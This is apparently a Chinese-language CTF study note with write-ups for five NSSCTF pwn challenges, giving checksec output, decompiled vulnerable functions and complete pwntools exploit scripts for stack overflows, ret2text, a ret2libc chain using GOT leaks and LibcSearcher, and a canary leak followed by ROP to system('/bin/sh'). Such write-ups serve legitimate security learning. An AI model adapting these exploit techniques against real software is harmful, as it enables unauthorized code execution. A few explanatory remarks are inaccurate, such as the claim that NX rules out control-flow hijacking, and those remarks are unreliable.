---
aliases:
  - "/knowledge/01-competition/practice/web/nssctf/pwn/"
---
## P100[CISCN 2019华北]PWN1
下载附件下来看一下
```
Arch:     amd64
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
Stripped:   No
```
只开了nx
代表我们不能劫持程序流，只能利用原有的程序
```c
int func()
{
  _BYTE v1[44]; // [rsp+0h] [rbp-30h] BYREF
  float v2; // [rsp+2Ch] [rbp-4h]

  v2 = 0.0;
  puts("Let's guess the number.");
  gets(v1);
  if ( v2 == 11.28125 )
    return system("cat /flag");
  else
    return puts("Its value should be 11.28125");
}
```
好像不需要劫持程序流，直接写完v1然后写v2就行了
注意一下不能直接在p32里面写11.28125，需要写对应的16进制的值，不能帮你转换
![[Pasted image 20260615090615.png]]
去程序里面找到相应的值，然后替换一下就行
```python
from pwn import *

# context(os="linux", arch="amd64", log_level="debug")

io = remote("node4.anna.nssctf.cn", 24219)

# io = process(".\[CISCN 2019华北]PWN1")

payload = b'A' * 44 + p64(0x41348000)

io.sendline(payload)#send不会输出换行符，只能用sendline

io.interactive()
```
# P390 [SWPUCTF 2021 新生赛]gift_pwn
```
Arch:     amd64
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
Stripped:   No
```

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  vuln(argc, argv, envp);
  return 0;
}
```

```c
ssize_t vuln()
{
  _BYTE buf[16]; // [rsp+0h] [rbp-10h] BYREF

  return read(0, buf, 0x64u);
}
```

```c
int gift()
{
  puts("Welcom new to NSS");
  return system("/bin/sh");
}
```

```python
from pwn import *

context(os="linux", arch="amd64", log_level="debug")

io = remote("node7.anna.nssctf.cn",29599)

exp = b"a" * (0x10+0x8) + p64(0x0000000000400451) +p64(0x4005b6)

io.send(exp)

io.interactive()
```
这道题目直接找到这个gift的地址就行了
注意与喜爱这道题目因为是64位，所以需要确保函数的地址是0结尾的
就是说需要找一个rop为ret的做过度
# P707 [BJDCTF 2020]babyrop
```
ssize_t vuln()
{
  _BYTE buf[32]; // [rsp+0h] [rbp-20h] BYREF

  puts("Pull up your sword and tell me u story!");
  return read(0, buf, 0x64u);
}
```
看起来好像是一个简单的栈溢出
先检查一下checksec
```
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```
然后去看偏移量，算法应该是32+8，但是保险起见还是cyclic一下
```
pwndbg> cyclic -l kaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa
Finding cyclic pattern of 4 bytes: b'kaaa' (hex: 0x6b616161)
Found at offset 40
```
确定了就是40，然后因为是64位利用链，所以还需要找pop_rdi进行程序的输入
找到
```
0x0000000000400733 : pop rdi ; ret
```
只需要先pop_rdi，然后跟上read的got位置，然后跟上put的plt位置就能够输出read的got位置
进行两次，方便libcsearch找函数
```
stage1 = flat(
    b"A" * offset,
    pop_rdi, elf.got["puts"], elf.plt["puts"],
    pop_rdi, elf.got["read"], elf.plt["puts"],
    elf.symbols["vuln"],
)
```
注意最后要加上vuln，因为需要第二次运行程序防止跑偏
exp如下
```python
from pwn import *
from LibcSearcher import LibcSearcher


context(os="linux", arch="amd64", log_level="info")

HOST = "node4.anna.nssctf.cn"
PORT = 28995
BIN = r"S:\share\tmp\pwn"

elf = ELF(BIN)
io = remote(HOST, PORT)

offset = 0x28
pop_rdi = 0x400733


def recv_libc_leak():
    """puts() 输出的 libc 指针为 6 字节有效地址，后面跟换行。"""
    data = io.recvuntil(b"\x7f")
    return u64(data[-6:].ljust(8, b"\x00"))


# 一次泄露 puts 和 read，给 LibcSearcher 两个约束，避免只靠 puts 时候选过多。
stage1 = flat(
    b"A" * offset,
    pop_rdi, elf.got["puts"], elf.plt["puts"],
    pop_rdi, elf.got["read"], elf.plt["puts"],
    elf.symbols["vuln"],
)
io.recvuntil(b"?")
io.sendline(stage1)

puts_addr = recv_libc_leak()
read_addr = recv_libc_leak()
log.success(f"puts = {puts_addr:#x}")
log.success(f"read  = {read_addr:#x}")

libc = LibcSearcher("puts", puts_addr)
libc.add_condition("read", read_addr)

# libc.rip 可能返回多个构建版本；本题候选的 system/bin_sh 偏移相同，取第一个即可。
if len(libc) > 1:
    libc.select_libc(0)

libc_base = puts_addr - libc.dump("puts")
system = libc_base + libc.dump("system")
bin_sh = libc_base + libc.dump("str_bin_sh")
log.success(f"libc base = {libc_base:#x}")
log.success(f"system    = {system:#x}")
log.success(f"/bin/sh   = {bin_sh:#x}")

# stage1 返回 vuln 后已经再次打印提示，进入 system('/bin/sh')。
io.recvuntil(b"Pull up your sword and tell me u story!")
stage2 = flat(b"A" * offset, pop_rdi, bin_sh, system)
io.sendline(stage2)
io.interactive()

```
# P3341 [MoeCTF 2022]rop64
查看一下checksec
```
Arch:     amd64
RELRO:      Partial RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
SHSTK:      Enabled
IBT:        Enabled
Stripped:   No
```
问题在于开了canary
```c
unsigned __int64 vuln()
{
  char s[40]; // [rsp+0h] [rbp-30h] BYREF
  unsigned __int64 v2; // [rsp+28h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  memset(s, 0, sizeof(s));
  read(0, s, 0x30u);
  printf("%s", s);
  read(0, s, 0x50u);
  return v2 - __readfsqword(0x28u);
}
```
这里是直接printf，所以可以利用我们直接写入字符串没有终止符的原理直接溢出到canary
所以直接找一个29位的字符，然后printf就会自动把剩下的canary直接输出出来
剩下的事情就是设计一个能够使用的payload
覆盖数组之后，加上gadget，然后加上返回地址，最后通过pop rdi把bin/sh探进去之后，就能直接system执行
```python
from pwn import *

context(os="linux", arch="amd64", log_level="debug")

# elf = ELF("./pwn")
# io = process("./pwn")
io = remote("node4.anna.nssctf.cn",29407)

io.recvuntil(b'Go Go Go!!!\n')

io.send(b'A' * 0x29)
io.recvuntil(b'A' * 0x29)

Canary = u64(io.recv(7).rjust(8, b'\x00'))
print(hex(Canary))

system = 0x401284
binsh = 0x404058
rdi = 0x4011DE
ret = 0x40101A

Payload = b'A' * (0x30 - 0x08) + p64(Canary) + p64(0xdeadbeef) + p64(rdi) + p64(binsh) + p64(system)

io.send(Payload)

io.interactive()
```
# P3405 [MoeCTF 2021]ret2text
```
Arch:     amd64
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
Stripped:   No
```
只开了nx，不允许在栈上面执行
文件里有backdoor，所以直接找到后门然后直接执行就行了
```python
from pwn import *

# io = remore()

io = process('./pwn')

offset = b'a'*(10 + 8) + p64(0x0000000000400546) + p64(0x0000000000400687)

io.send(offset)

io.interactive()
```


